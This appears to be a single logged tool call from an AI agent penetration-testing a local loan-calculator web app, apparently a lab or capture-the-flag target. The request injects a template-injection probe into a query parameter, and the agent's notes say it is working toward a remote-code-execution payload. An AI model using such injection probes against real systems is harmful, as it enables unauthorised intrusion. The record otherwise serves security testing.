# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if 200 loan_principal=5 then single-arg calls work and comma/multi-arg is the 500 root cause; if 500 then all function calls fail","directly_call_identifier":"probe_print_single_arg_len","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%print(len('hello'))%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"},"next_movements":[{"content":"隔离单参数函数调用：测试{%print(len('hello'))%}是否返回数字5，判定500根因是逗号/多参数还是所有函数调用均受限","id":"rce_payload_construction","op":"doing"}],"server_name":"yakit"}
```

